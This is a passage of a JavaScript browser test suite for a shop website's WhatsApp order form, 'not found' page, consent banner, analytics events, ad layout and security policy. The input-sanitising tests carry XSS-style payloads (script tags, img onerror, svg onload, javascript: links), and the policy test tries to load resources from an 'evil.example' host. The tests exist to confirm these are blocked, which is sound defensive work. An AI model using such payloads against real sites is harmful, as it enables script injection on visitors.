    var numbers = MZ.products.map(function (product) { return product.number; });
    // Several design numbers typed in a row can add up like a card number. Find such a row and make sure it is let through.
    var lucky = '';
    numbers.forEach(function (a) { numbers.forEach(function (b) { numbers.forEach(function (c) { numbers.forEach(function (d) {
      if (!lucky && luhn(a + b + c + d)) lucky = [a, b, c, d].join(' ');
    }); }); }); });
    if (lucky) harmless.push(lucky);
    info('designNumbersThatLookLikeACard', lucky);
    harmless.forEach(function (sample) {
      fill({ note: sample });
      url = send();
      check('ordinary numbers are let through: ' + sample, !!url && messageOf(url).indexOf(sample) >= 0 && error.hidden && !text(error), text(error));
    });

    // 5. Text that tries to be code
    var before = doc.body.getElementsByTagName('*').length;
    var hostileName = '<img src=x onerror="window.__xss=1">';
    var hostileNote = '"><script>window.__xss=2</script>\n<svg/onload=window.__xss=3>\njavascript:window.__xss=4 &text=evil&phone=1234567890 %0A%0D #top https://evil.example/?a=b';
    fill({ name: hostileName, design: 'design-1047', size: 'king', note: hostileNote });
    url = send();
    check('hostile text: the link still goes only to the shop\'s WhatsApp', !!url && isShopLink(url), url);
    equal('hostile text: it arrives as plain words, exactly as typed', messageOf(url), orderText(palm, king, { quantity: 1, name: hostileName, note: hostileNote }));
    check('hostile text: nothing was added to the page', doc.body.getElementsByTagName('*').length === before && !doc.querySelector('img[src="x"]') && error.hidden);
    await wait(150);
    check('hostile text: nothing ran', window.__xss === undefined);

    // A tampered choice list (someone editing the page in their own browser)
    var fake = doc.createElement('option');
    fake.value = '"><img src=x onerror=window.__xss=5>';
    fake.textContent = 'fake';
    $('f-design').appendChild(fake);
    fill({ design: fake.value, size: 'king' });
    equal('a design that is not in the shop is ignored', messageOf(send()), orderText(null, king, { quantity: 1 }));
    fake.remove();

    // 6. Length limits also hold when the field's own limit is bypassed
    fill({ name: new Array(301).join('A'), note: new Array(2001).join('B') });
    var long = messageOf(send());
    equal('a name is cut to 60 characters', (/Name: (A+)/.exec(long) || [])[1].length, 60);
    equal('a message is cut to 500 characters', (/Message: (B+)/.exec(long) || [])[1].length, 500);

    fill({ name: 'Ali\u0000\u0007\u001b\u007f Khan', note: 'one\t\ttwo   three' });
    var tidy = messageOf(send());
    check('hidden control characters are removed and spacing is tidied', tidy.indexOf('Name: Ali Khan') >= 0 && tidy.indexOf('Message: one two three') >= 0, JSON.stringify(tidy));

    fill({ name: 'Sara\nDesign: 9999 (Free)\r\nSize: King', design: 'design-1047' });
    var lines = messageOf(send()).split('\n');
    check('a name cannot add extra lines to the order',
      lines.filter(function (line) { return /^Design: /.test(line); }).length === 1 && lines.filter(function (line) { return /^Size: /.test(line); }).length === 1 &&
      lines.filter(function (line) { return /^Name: Sara.*9999.*King$/.test(line); }).length === 1, JSON.stringify(lines));

    fill({ note: 'first line\n\n\n\n\nsecond line\r\nthird line' });
    equal('a message keeps its lines, without long gaps', messageOf(send()), MZ.messages.general + '\n\nMessage: first line\n\nsecond line\nthird line');

    var urdu = '\u0645\u062c\u06be\u06d2 \u0688\u0628\u0644 \u0633\u0627\u0626\u0632 \u0686\u0627\u06c1\u06cc\u06d2';
    fill({ name: '\u0639\u0627\u0626\u0634\u06c1', note: urdu + ' \ud83d\ude0a' });
    equal('Urdu writing and emoji arrive unchanged', messageOf(send()), MZ.messages.general + '\n\nName: \u0639\u0627\u0626\u0634\u06c1\nMessage: ' + urdu + ' \ud83d\ude0a');

    // An emoji cut in half by the length limit must not stop the form from working.
    fill({ name: new Array(60).join('A') + '\ud83d\ude0a' });
    url = send();
    check('a symbol cut in half by the length limit does not break the form', !!url && isShopLink(url) && /Name: A{59}$/.test(messageOf(url)), url ? JSON.stringify(messageOf(url).slice(-70)) : 'nothing was opened');

    fill({ name: 'A\ud83d B' });
    url = send();
    check('a broken character in the middle of the text does not break the form either', !!url && isShopLink(url) && /Name: A B$/.test(messageOf(url)), url ? JSON.stringify(messageOf(url).slice(-20)) : 'nothing was opened');

    fill({ name: 'Name', design: 'design-1047', size: 'superking', quantity: '99', note: new Array(501).join('\u0639') });
    url = send();
    info('longestLinkLength', url ? url.length : 0);
    check('the longest possible message still makes a link of reasonable length (under 8,000 characters)', !!url && url.length < 8000, url ? url.length : '');

    equal('WhatsApp was the only thing opened', log.opened.filter(function (address) { return !isShopLink(address); }).length, 0);
    equal('the page never tried to leave for another site', log.navigated.length, 0);
    check('nothing typed was saved in the browser', Object.keys(localStorage).length === 0 && doc.cookie === '');
    check('nothing typed was put in the page address', location.search.indexOf('Ayesha') < 0 && location.hash === '');
  };

  // Some in-app browsers refuse to open a new tab. The form must then open WhatsApp in the same tab.
  tests['form-popup-blocked'] = async function () {
    fill({ name: 'Ayesha Khan', design: 'design-1051', size: 'double', quantity: '1' });
    send();
    await wait(200);
    check('with new tabs blocked, WhatsApp opens in the same tab instead', log.navigated.length === 1 && isShopLink(log.navigated[0]), log.navigated.join(' , '));
    equal('the message is the same', messageOf(log.navigated[0] || ''), orderText(byId(MZ.products, 'design-1051'), byId(MZ.sizes, 'double'), { quantity: 1, name: 'Ayesha Khan' }));
  };

  /* =====================================================================
     hostile page addresses
     ===================================================================== */

  tests['hostile-address'] = async function () {
    await wait(250);
    var page = doc.documentElement.innerHTML;
    check('nothing from the address is written into the page', page.indexOf('__xss=') < 0 && page.indexOf('onerror=window') < 0);
    check('nothing from the address ran', window.__xss === undefined);
    check('no picture or script was added from the address', !doc.querySelector('img[src="x"], svg[onload], iframe'));
    if ($('wa-form')) {
      equal('the form is not filled in from the address', [$('f-name').value, $('f-design').value, $('f-size').value, $('f-message').value].join('|'), '|||');
      equal('quantity stays at 1', $('f-quantity').value, '1');
    }
    var canonical = attr('link[rel="canonical"]', 'href');
    if (canonical) equal('the canonical address ignores everything after the ?', canonical, (on.live ? SITE : '') + location.pathname);
    else check('an unknown address shows the "not found" page, kept out of search', /noindex/.test(attr('meta[name="robots"]', 'content')) && /not here/.test(text(doc.querySelector('h1'))));
    var wrong = all('a[href*="wa.me"]').filter(function (link) { return !isShopLink(link.href); });
    check('every WhatsApp link is still the shop\'s own', wrong.length === 0, wrong.map(function (link) { return link.href; }).join(' , '));
    check('the address cannot change where the site sends WhatsApp messages', MZ.whatsapp === NUMBER);
  };

  /* =====================================================================
     "not found" page
     ===================================================================== */

  tests['not-found'] = async function () {
    equal('heading', text(doc.querySelector('h1')), 'This page is not here.');
    check('kept out of search engines', /noindex/.test(attr('meta[name="robots"]', 'content')) && !doc.querySelector('link[rel="canonical"]'));
    var links = all('main a').map(function (link) { return new URL(link.href).pathname; });
    equal('offers the shop and the home page', links.join(' '), '/shop/ /');
    check('styles and pictures still load from a deep address', getComputedStyle(doc.body).backgroundColor !== 'rgba(0, 0, 0, 0)' && all('img').filter(shown).every(function (img) { return img.complete && img.naturalWidth > 0; }));
    check('the menu still works from a deep address', all('#site-nav a').every(function (link) { return link.getAttribute('href').charAt(0) === '/' || isShopLink(link.href); }));
  };

  /* =====================================================================
     privacy: nothing optional is set up
     ===================================================================== */

  tests['privacy-off'] = async function () {
    await wait(150);
    check('no privacy bar, because there is nothing to ask about', !doc.querySelector('.consent'));
    expectNothingStarted('nothing switched on');
    check('nothing is saved in the browser', Object.keys(localStorage).length === 0);

    var opener = doc.querySelector('footer [data-privacy-open]');
    check('"Privacy preferences" is in the footer', shown(opener));
    var inText = doc.querySelector('main [data-privacy-open]');
    if (inText) {
      inText.click();
      await frames();
      var opened = doc.querySelector('dialog.prefs');
      check('the "Open privacy preferences" button in the text opens the same panel', !!opened && opened.open);
      if (opened && opened.open) opened.close();
      await frames();
    }
    opener.focus();
    opener.click();
    await frames();
    var dialog = doc.querySelector('dialog.prefs');
    check('it opens a panel', !!dialog && dialog.open && shown(dialog));
    check('the panel is a proper dialog with a title', !!dialog && dialog.matches(':modal') && text($('prefs-title')) === 'Privacy preferences' && dialog.getAttribute('aria-labelledby') === 'prefs-title');
    check('the panel says no analytics or advertising cookies are used', /does not use analytics or advertising cookies at the moment/.test(text(dialog)));
    var essential = $('prefs-essential');
    check('"Essential" is on and cannot be switched off', !!essential && essential.checked && essential.disabled);
    check('no analytics or advertising switches are offered', !$('prefs-analytics') && !$('prefs-ads'));
    check('keyboard focus moves into the panel', !!dialog && dialog.contains(doc.activeElement));
    var close = dialogButton('Close');
    check('there is a Close button', !!close);
    if (close) close.click();
    await frames();
    check('Close removes the panel and returns to the footer link', !doc.querySelector('dialog.prefs') && doc.activeElement === opener);
    check('opening and closing the panel saves nothing', Object.keys(localStorage).length === 0 && doc.cookie === '');
    expectNothingStarted('after closing the panel');
  };

  // A "yes" left in the browser from an earlier time must not start anything when nothing is switched on.
  tests['stale-choice'] = async function () {
    await wait(200);
    check('no privacy bar', !doc.querySelector('.consent'));
    expectNothingStarted('an old "yes" saved in the browser, with nothing switched on');
  };

  /* =====================================================================
     privacy: first visit
     ===================================================================== */

  tests['consent-first'] = async function () {
    await wait(150);
    var bar = doc.querySelector('.consent');
    if (!check('the privacy bar is shown on a first visit', shown(bar))) return;
    check('it is the first thing in the page, so keyboard and screen reader users meet it first', doc.body.firstElementChild === bar);
    equal('it has a name for screen readers', bar.getAttribute('aria-label'), 'Privacy choices');
    var buttons = all('button', bar);
    equal('the three choices', buttons.map(text).join(' | '), 'Accept all | Reject non-essential | Manage preferences');
    var accept = buttons[0];
    var reject = buttons[1];
    var a = getComputedStyle(accept);
    var r = getComputedStyle(reject);
    var different = ['fontSize', 'fontWeight', 'fontFamily', 'color', 'backgroundColor', 'borderTopColor', 'borderTopWidth', 'borderTopStyle', 'paddingTop', 'paddingBottom', 'letterSpacing', 'textTransform', 'opacity']
      .filter(function (key) { return a[key] !== r[key]; });
    check('"Accept all" and "Reject non-essential" look exactly the same', different.length === 0 && accept.className === reject.className, different.join(', '));
    var ab = accept.getBoundingClientRect();
    var rb = reject.getBoundingClientRect();
    check('they are the same height, side by side', Math.abs(ab.height - rb.height) < 1 && Math.abs(ab.top - rb.top) < 1, Math.round(ab.top) + '/' + Math.round(rb.top));
    check('"Reject" is not smaller than "Accept"', rb.width >= ab.width - 1, Math.round(ab.width) + ' vs ' + Math.round(rb.width));
    check('both are big enough to tap (44px)', ab.height >= 44 && rb.height >= 44, Math.round(ab.height));
    check('both can be tapped (nothing lies on top)', onTop(accept) && onTop(reject) && onTop(buttons[2]));
    var words = text(bar);
    check('it says what the cookies are for, and that the site works either way', words.indexOf('We would like to use cookies from Google ' + purposeText() + '.') === 0 && /They stay off unless you agree, and the site works the same either way\./.test(words), words);
    var policy = bar.querySelector('a');
    check('it links to the Cookie Policy', !!policy && new URL(policy.href).pathname === '/cookie-policy/' && (await lookUp('/cookie-policy/')).ok);

    check('nothing is saved before a choice', localStorage.getItem('mz-consent') === null);
    expectNothingStarted('before a choice');

    var space = parseFloat(getComputedStyle(doc.body).paddingBottom);
    check('the page leaves room for the bar, so the bar never hides the end of the page', Math.abs(space - bar.offsetHeight) <= 1, space + ' vs ' + bar.offsetHeight);
    info('barHeight', bar.offsetHeight);
    info('barShareOfScreen', Math.round(bar.offsetHeight / innerHeight * 100) + '%');
    check('the bar takes less than half the screen', bar.offsetHeight < innerHeight * 0.5, bar.offsetHeight + ' of ' + innerHeight);
    var float = doc.querySelector('.float').getBoundingClientRect();
    check('the floating WhatsApp button sits above the bar, not under it', float.bottom <= bar.getBoundingClientRect().top && onTop(doc.querySelector('.float')), Math.round(float.bottom) + ' vs ' + Math.round(bar.getBoundingClientRect().top));
    jump(doc.documentElement.scrollHeight);
    await frames();
    var legal = doc.querySelector('.site-footer__legal').getBoundingClientRect();
    check('at the end of the page the footer links are still above the bar', legal.bottom <= bar.getBoundingClientRect().top + 1, Math.round(legal.bottom) + ' vs ' + Math.round(bar.getBoundingClientRect().top));
    check('the footer\'s "Privacy preferences" can be tapped while the bar is showing', onTop(doc.querySelector('[data-privacy-open]')));
    jump(0);

    // Using the site without answering
    var main = doc.querySelector('main a.btn');
    jump(Math.max(0, main.getBoundingClientRect().top + window.scrollY - 160));
    await frames();
    check('the page can be used without answering', onTop(main));
    jump(0);
    check('using the site does not count as agreeing', localStorage.getItem('mz-consent') === null && googleScripts().length === 0);
  };

  /* =====================================================================
     privacy: making a choice (the way is given in __x)
     ===================================================================== */

  tests['consent-choose'] = async function () {
    await wait(150);
    var want;
    var label = extra;

    if (extra === 'accept') { barButton('Accept all').click(); want = { analytics: true, ads: true }; }
    else if (extra === 'reject') { barButton('Reject non-essential').click(); want = { analytics: false, ads: false }; }
    else {
      barButton('Manage preferences').click();
      await frames();
      var dialog = doc.querySelector('dialog.prefs');
      if (!check(label + ': "Manage preferences" opens the panel', !!dialog && dialog.open && dialog.matches(':modal'))) return;
      var analyticsBox = $('prefs-analytics');
      var adsBox = $('prefs-ads');
      check(label + ': the panel offers exactly the services that are set up', !!analyticsBox === on.analytics && !!adsBox === on.ads);
      check(label + ': nothing optional is ticked in advance', (!analyticsBox || !analyticsBox.checked) && (!adsBox || !adsBox.checked));
      check(label + ': "Essential" is on and cannot be switched off', $('prefs-essential').checked && $('prefs-essential').disabled);
      check(label + ': each switch has a label and an explanation', all('.prefs__row input', dialog).every(function (input) { return !!nameOf(input) && !!text($(input.getAttribute('aria-describedby'))); }));
      equal(label + ': the buttons', all('.prefs__actions button', dialog).map(text).join(' | '), 'Save my choices | Accept all | Reject non-essential');
      check(label + ': the panel fits on the screen', dialog.getBoundingClientRect().bottom <= innerHeight && dialog.getBoundingClientRect().top >= 0 && dialog.getBoundingClientRect().right <= innerWidth);
      check(label + ': opening the panel has not saved or started anything', localStorage.getItem('mz-consent') === null && googleScripts().length === 0);

      if (extra === 'manage-none') { dialogButton('Save my choices').click(); want = { analytics: false, ads: false }; }
      else if (extra === 'manage-analytics') { analyticsBox.click(); dialogButton('Save my choices').click(); want = { analytics: true, ads: false }; }
      else if (extra === 'manage-ads') { adsBox.click(); dialogButton('Save my choices').click(); want = { analytics: false, ads: true }; }
      else if (extra === 'manage-accept') { dialogButton('Accept all').click(); want = { analytics: true, ads: true }; }
      else if (extra === 'manage-reject') { analyticsBox && analyticsBox.click(); dialogButton('Reject non-essential').click(); want = { analytics: false, ads: false }; }
    }
    await frames();
    await wait(200);
    check(label + ': the panel is closed', !doc.querySelector('dialog.prefs'));
    expectSaved(label, want);
    expectOutcome(label, want);

    // Asking again must not start anything twice.
    doc.querySelector('[data-privacy-open]').click();
    await frames();
    var again = doc.querySelector('dialog.prefs');
    check(label + ': the footer link opens the panel again, showing the choice just made',
      !!again && (!$('prefs-analytics') || $('prefs-analytics').checked === !!(want.analytics && on.analytics)) && (!$('prefs-ads') || $('prefs-ads').checked === !!(want.ads && on.ads)));
    dialogButton('Save my choices').click();
    await frames();
    await wait(150);
    expectOutcome(label + ', saved again unchanged', want);
  };

  /* =====================================================================
     privacy: a choice saved on an earlier visit (given in __seed)
     ===================================================================== */

  tests['consent-saved'] = async function () {
    await wait(200);
    var cases = {
      'accept': { analytics: true, ads: true },
      'reject': { analytics: false, ads: false },
      'analytics': { analytics: true, ads: false },
      'not-boolean': { analytics: false, ads: false },   // a tampered value never counts as a yes
      'expired': null, 'future': null, 'old-version': null, 'broken': null
    };
    var want = cases[seed];
    if (want) {
      expectOutcome('saved choice "' + seed + '"', want);
    } else {
      check('saved choice "' + seed + '" is not trusted: the bar asks again', shown(doc.querySelector('.consent')));
      expectNothingStarted('saved choice "' + seed + '"');
    }
  };

  /* =====================================================================
     privacy: the choice follows the visitor to the next page
     ===================================================================== */

  tests['consent-remembered'] = async function () {
    await wait(150);
    if (out.step === 0) {
      barButton(extra === 'reject' ? 'Reject non-essential' : 'Accept all').click();
      await wait(200);
      allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);
      beforeLeaving();
      var next = new URL('/shop/', location.href);
      next.search = location.search;
      location.assign(next.href);
      return MOVING;
    }
    equal('the next page is the shop', location.pathname, '/shop/');
    expectOutcome('on the next page', extra === 'reject' ? { analytics: false, ads: false } : { analytics: true, ads: true });
  };

  /* =====================================================================
     privacy: changing your mind
     ===================================================================== */

  tests['consent-withdraw'] = async function () {
    await wait(200);
    if (out.step === 0) {
      expectOutcome('before withdrawing', { analytics: true, ads: true });
      // Cookies like the ones Google's code would have set, plus one that has nothing to do with Google.
      ['_ga=GA1.1.111.222', '_ga_TEST000000=GS1.1.1.1', '_gid=GA1.1.3', '_gcl_au=1.1.5', '__gads=ID=1', '__gpi=UID=1', 'keepme=1'].forEach(function (cookie) {
        doc.cookie = cookie + '; path=/; max-age=600';
      });
      out.memo.cookiesBefore = doc.cookie;
      var opener = doc.querySelector('[data-privacy-open]');
      opener.click();
      await frames();
      check('the panel shows what is currently allowed', (!$('prefs-analytics') || $('prefs-analytics').checked) && (!$('prefs-ads') || $('prefs-ads').checked));
      beforeLeaving();
      dialogButton('Reject non-essential').click();   // the page reloads itself here
      return MOVING;
    }
    check('the page started afresh after the choice was withdrawn', out.step === 1);
    expectSaved('after withdrawing', { analytics: false, ads: false });
    expectOutcome('after withdrawing', { analytics: false, ads: false });
    var left = doc.cookie.split(';').map(function (part) { return part.split('=')[0].trim(); }).filter(Boolean);
    check('Google\'s cookies were removed', left.filter(function (name) { return /^(_ga|_gid|_gcl|__gads|__gpi)/.test(name); }).length === 0, left.join(', ') + ' (before: ' + out.memo.cookiesBefore + ')');
    check('a cookie that is not Google\'s was left alone', left.indexOf('keepme') >= 0, left.join(', '));
    doc.cookie = 'keepme=; Max-Age=0; path=/';
  };

  /* =====================================================================
     analytics events
     ===================================================================== */

  function lastEvent(name) {
    var list = eventsNamed(name);
    return list.length ? JSON.stringify(list[list.length - 1]) : '(none)';
  }

  async function doTrackedActions() {
    var done = {};
    var detail = doc.querySelector('.pd[data-product]');
    if (detail) {
      detail.querySelector('.chip input[value="king"]').click();
      detail.querySelector('[data-order]').click();
      done.order = true;
    }
    doc.querySelector('.float').click();
    doc.querySelector('.skip').click();          // a link inside the page: not something to count
    var map = all('a').filter(function (link) { return /google\.com\/maps/.test(link.href); })[0];
    if (map) { map.click(); done.map = true; }
    if ($('wa-form')) {
      fill({ name: 'Zainab Bibi', design: 'design-1050', note: 'My phone is 0300 1234567 and I live near the bazaar' });
      send();
      done.form = true;
    }
    await wait(120);
    return done;
  }

  tests.tracking = async function () {
    await wait(200);
    allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);
    var detail = doc.querySelector('.pd[data-product]');
    var product = detail ? byId(MZ.products, detail.getAttribute('data-product')) : null;

    if (seed !== 'accept' && seed !== 'analytics') {
      // No yes to analytics: whatever the visitor does, nothing may be recorded.
      await doTrackedActions();
      if (seed === 'reject') check('after a "no": no event is recorded', anyEvents().length === 0, JSON.stringify(anyEvents()));
      else check('before any choice: nothing at all is handed to Google', layer().length === 0, JSON.stringify(layer()).slice(0, 300));
      check('no analytics script is asked for', googleScripts().length === 0);

      if (extra === 'then-reject') {
        barButton('Reject non-essential').click();
        await wait(150);
        check('a "no" throws away what was noted while waiting', anyEvents().length === 0, JSON.stringify(anyEvents()));
      }
      if (extra === 'then-accept') {
        barButton('Accept all').click();
        await wait(150);
        var names = layer().map(function (entry) { return Array.isArray(entry) ? entry[0] + (entry[0] === 'event' ? ':' + entry[1] : '') : (entry && entry.event); });
        var config = names.indexOf(on.gtm ? 'gtm.js' : 'config');
        var firstEvent = -1;
        names.forEach(function (name, index) { if (firstEvent < 0 && /^event:|^(view_item|whatsapp_click|contact_form_submit|outbound_click)$/.test(String(name))) firstEvent = index; });
        check('after a "yes", what was noted on this page is sent, and only after Analytics has started', firstEvent > config && config >= 0, names.join(' > '));
        if (product) equal('the product view from before the choice is among it', eventsNamed('view_item').length, 1);
      }
      return;
    }

    if (product) {
      equal('opening a design page counts one product view', eventsNamed('view_item').length, 1);
      equal('the product view carries the design number and name only', lastEvent('view_item'), JSON.stringify({ items: [{ item_id: product.number, item_name: product.name }] }));
    } else {
      equal('no product view on a page that is not a design', eventsNamed('view_item').length, 0);
    }

    var did = await doTrackedActions();
    var clicks = eventsNamed('whatsapp_click');
    if (did.order) {
      equal('the order button: one WhatsApp click with the design and size', JSON.stringify(clicks[0]), JSON.stringify({ placement: 'product-page', item_id: product.number, size: 'king' }));
    }
    equal('the floating button: a WhatsApp click that says where it was', JSON.stringify(clicks[clicks.length - 1]), JSON.stringify({ placement: 'floating-button' }));
    equal('WhatsApp clicks counted', clicks.length, did.order ? 2 : 1);
    if (did.map) equal('the map link counts as a click to another website', lastEvent('outbound_click'), JSON.stringify({ link_domain: 'www.google.com' }));
    else equal('a link inside the site is not counted as leaving', eventsNamed('outbound_click').length, 0);
    if (did.form) {
      equal('sending the form counts once, with only yes/no answers', lastEvent('contact_form_submit'), JSON.stringify({ has_design: true, has_size: false }));
      equal('the form is counted once', eventsNamed('contact_form_submit').length, 1);
    }
    var everything = JSON.stringify(layer());
    check('no name, phone number or message text is ever recorded', !/Zainab|0300|bazaar|Assalam|My phone/.test(everything), everything.slice(0, 400));
    check('the WhatsApp message itself is never recorded', everything.indexOf('wa.me') < 0 && everything.indexOf('text=') < 0);
    var allowedKeys = ['items', 'placement', 'item_id', 'size', 'has_design', 'has_size', 'link_domain'];
    var keys = {};
    ['view_item', 'whatsapp_click', 'contact_form_submit', 'outbound_click'].forEach(function (name) {
      eventsNamed(name).forEach(function (details) { Object.keys(details).forEach(function (key) { keys[key] = true; }); });
    });
    var extraKeys = Object.keys(keys).filter(function (key) { return allowedKeys.indexOf(key) < 0; });
    check('events carry only the few details listed in the privacy policy', extraKeys.length === 0, extraKeys.join(', '));
    equal('only the four kinds of event are sent', anyEvents().map(function (entry) { return Array.isArray(entry) ? entry[1] : entry.event; }).filter(function (name, index, list) { return list.indexOf(name) === index; }).sort().join(','),
      ['whatsapp_click'].concat(product ? ['view_item'] : [], did.map ? ['outbound_click'] : [], did.form ? ['contact_form_submit'] : []).sort().join(','));
  };

  /* =====================================================================
     advertisements: where they sit and how the page behaves around them
     ===================================================================== */

  tests['ads-layout'] = async function () {
    await wait(250);
    allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);
    var slots = all('.ad-slot[data-ad]');
    var path = location.pathname;
    var expected = path === '/' ? 'home-mid' : path === '/shop/' ? 'shop-after-collection' : /^\/blog\/.+/.test(path) ? 'article-end' : '';
    equal('placements on this page', slots.map(function (slot) { return slot.getAttribute('data-ad'); }).join(','), expected);
    if (!expected) {
      expectOutcome('a page without a placement', { analytics: true, ads: true });
      return;
    }

    var slot = slots[0];
    var unit = slot.querySelector('ins.adsbygoogle');
    if (!check('the placement is showing after a "yes" to advertising', shown(slot) && !!unit)) return;
    check('it is not inside the header, menu, footer, a form or the product list', !slot.closest('header, nav, footer, form, .products, .covers, .pd, .hero, .pagehero'));
    equal('it is its own part of the page, named for screen readers', slot.tagName + ' ' + slot.getAttribute('aria-label'), 'ASIDE Advertisement');
    var beforeIt = slot.previousElementSibling;
    var afterIt = slot.nextElementSibling;
    info('adSitsBetween', describe(beforeIt).slice(0, 60) + '  <ad>  ' + describe(afterIt).slice(0, 60));
    check('it sits between two sections of the page, not inside one', !!beforeIt && !!afterIt && /SECTION|DIV|FIGURE/.test(beforeIt.tagName) && slot.parentElement.matches('main, article'));
    check('it is below the first screen', slot.getBoundingClientRect().top + window.scrollY > innerHeight, Math.round(slot.getBoundingClientRect().top + window.scrollY));
    check('it is no wider than the page', slot.getBoundingClientRect().right <= innerWidth && slot.getBoundingClientRect().left >= 0);
    check('space is kept for it, so the page does not jump when it fills', unit.getBoundingClientRect().height >= 250, Math.round(unit.getBoundingClientRect().height));
    check('there is no pop-up, overlay or sticky advertisement', all('.ad-slot, ins.adsbygoogle').every(function (node) { return !/fixed|sticky/.test(getComputedStyle(node).position); }) && all('dialog[open]').length === 0);

    // Distance to the nearest thing a visitor might want to tap.
    var page = function (node) { var box = node.getBoundingClientRect(); return { top: box.top + window.scrollY, bottom: box.bottom + window.scrollY, left: box.left, right: box.right }; };
    var ad = page(slot);
    var nearest = { gap: Infinity, what: '' };
    all('a[href], button, input, select, textarea, summary, label').filter(shown).forEach(function (node) {
      if (slot.contains(node) || node.closest('.float, .consent, .site-header, .skip')) return;
      var box = page(node);
      if (box.right < ad.left || box.left > ad.right) return;
      var gap = box.top >= ad.bottom ? box.top - ad.bottom : ad.top >= box.bottom ? ad.top - box.bottom : 0;
      if (gap < nearest.gap) nearest = { gap: gap, what: describe(node) };
    });
    info('nearestButtonToAd', Math.round(nearest.gap) + 'px: ' + nearest.what);
    check('no link or button is within 48px of the advertisement', nearest.gap >= 48, Math.round(nearest.gap) + 'px from ' + nearest.what);

    // The floating WhatsApp button must never lie over the advertisement.
    var float = doc.querySelector('.float');
    var collisions = 0;
    var steppedAside = 0;
    var wrongLook = 0;
    var end = Math.min(doc.documentElement.scrollHeight - innerHeight, ad.bottom + 200);
    for (var y = Math.max(0, ad.top - innerHeight - 200); y <= end; y += 40) {
      jump(y);
      await frames();
      var aside = float.classList.contains('is-aside');
      var f = float.getBoundingClientRect();
      var b = slot.getBoundingClientRect();
      var near = b.bottom > f.top - 8 && b.top < f.bottom + 8 && b.right > f.left - 8 && b.left < f.right + 8;
      if (near && !aside) collisions++;
      if (aside) {
        steppedAside++;
        var look = getComputedStyle(float);
        if (look.visibility !== 'hidden' || look.pointerEvents !== 'none') wrongLook++;
        if (!near && !(b.bottom > f.top - 17 && b.top < f.bottom + 17 && b.right > f.left - 17 && b.left < f.right + 17)) wrongLook++;
      }
    }
    check('the floating WhatsApp button is never on or right beside the advertisement', collisions === 0, collisions + ' positions');
    var overlapsSideways = slot.getBoundingClientRect().right > float.getBoundingClientRect().left - 16;
    info('floatStepsAside', steppedAside + ' scroll positions' + (overlapsSideways ? '' : ' (the advertisement never reaches the button at this width)'));
    if (overlapsSideways) check('it steps aside while the advertisement passes under it', steppedAside > 0 && wrongLook === 0, steppedAside + ' / ' + wrongLook);
    else check('it stays put when the advertisement is nowhere near it', steppedAside === 0);
    jump(0);
    await frames();
    check('it is back, and can be tapped, once the advertisement has gone by', !float.classList.contains('is-aside') && shown(float) && onTop(float));
    check('WhatsApp buttons on the page still work', all('main a[data-wa]').filter(shown).every(function (link) { return isShopLink(link.href); }));
  };

  /* =====================================================================
     the security policy, tried out
     ===================================================================== */

  async function attempt(kind, target) {
    var before = log.csp.length;
    var ran = false;
    if (kind === 'script') {
      await new Promise(function (resolve) {
        var node = doc.createElement('script');
        node.onload = node.onerror = resolve;
        node.src = target;
        doc.head.appendChild(node);
        setTimeout(resolve, 2500);
      });
    } else if (kind === 'picture') {
      await new Promise(function (resolve) {
        var img = new Image();
        img.onload = img.onerror = resolve;
        img.src = target;
        setTimeout(resolve, 2500);
      });
    } else if (kind === 'request') {
      try { await fetch(target, { mode: 'no-cors', cache: 'no-store' }); } catch (error) { /* blocked or unreachable: told apart below */ }
    } else if (kind === 'beacon') {
      try { navigator.sendBeacon(target, 'x=1'); } catch (error) { /* same */ }
    } else if (kind === 'frame') {
      await new Promise(function (resolve) {
        var frame = doc.createElement('iframe');
        frame.width = 1;
        frame.height = 1;
        frame.onload = function () { setTimeout(function () { frame.remove(); resolve(); }, 60); };
        frame.src = target;
        doc.body.appendChild(frame);
        setTimeout(function () { frame.remove(); resolve(); }, 1500);
      });
    } else if (kind === 'object') {
      var object = doc.createElement('object');
      object.data = target;
      doc.body.appendChild(object);
      await wait(300);
      object.remove();
    } else if (kind === 'script written into the page') {
      window.__ran = 0;
      var inline = doc.createElement('script');
      inline.textContent = 'window.__ran = 1;';
      doc.head.appendChild(inline);
      inline.remove();
      ran = window.__ran === 1;
    } else if (kind === 'on-click attribute') {
      window.__ran = 0;
      var button = doc.createElement('button');
      button.setAttribute('onclick', 'window.__ran = 1');
      doc.body.appendChild(button);
      button.click();
      button.remove();
      ran = window.__ran === 1;
    } else if (kind === 'javascript: link') {
      window.__ran = 0;
      var link = doc.createElement('a');
      link.href = 'javascript:window.__ran=1';
      doc.body.appendChild(link);
      log.guard = false;
      link.click();
      log.guard = true;
      await wait(80);
      link.remove();
      ran = window.__ran === 1;
    } else if (kind === 'text turned into code (eval)') {
      window.__ran = 0;
      try { (0, eval)('window.__ran = 1'); } catch (error) { /* refused */ }
      try { new Function('window.__ran = 1')(); } catch (error) { /* refused */ }
      ran = window.__ran === 1;
    } else if (kind === 'style attribute') {
      var box = doc.createElement('div');
      box.setAttribute('style', 'position: fixed; top: 0; left: 0; width: 7px; height: 7px');
      doc.body.appendChild(box);
      ran = getComputedStyle(box).position === 'fixed';
      box.remove();
    } else if (kind === 'style block') {
      var style = doc.createElement('style');
      style.textContent = 'html { --probe: 1; }';
      doc.head.appendChild(style);
      ran = getComputedStyle(doc.documentElement).getPropertyValue('--probe').trim() === '1';
      style.remove();
    } else if (kind === 'base address') {
      var base = doc.createElement('base');
      base.href = target;
      doc.head.insertBefore(base, doc.head.firstChild);
      ran = doc.baseURI.indexOf(target) === 0;
      base.remove();
    } else if (kind === 'form sent elsewhere') {
      var form = doc.createElement('form');
      form.method = 'post';
      form.action = target;
      form.hidden = true;
      doc.body.appendChild(form);
      // The browser applies this rule itself, after the page has been told a move is coming, so the
      // test's own guard stands aside for a moment. If the rule did not hold, this page would be
      // replaced and the test would be reported as not finishing.
      log.letGo = true;
      form.submit();
      await wait(500);
      log.letGo = false;
      form.remove();
      ran = false;
    }
    await wait(120);
    var refused = log.csp.length > before;
    return { refused: refused && !ran, ran: ran, note: refused ? log.csp[log.csp.length - 1] : 'no refusal reported' };
  }

  tests.policy = async function () {
    await wait(150);
    allow.csp.push(/./);       // this test provokes refusals on purpose
    allow.failed.push(/./);    // and the test browser cannot reach other servers at all
    allow.errors.push(/./);

    var EVIL = 'https://evil.example';
    var plan = [
      // [kind, address, should it be let through?]
      ['picture', '/images/favicon.png', true],
      ['request', '/robots.txt', true],
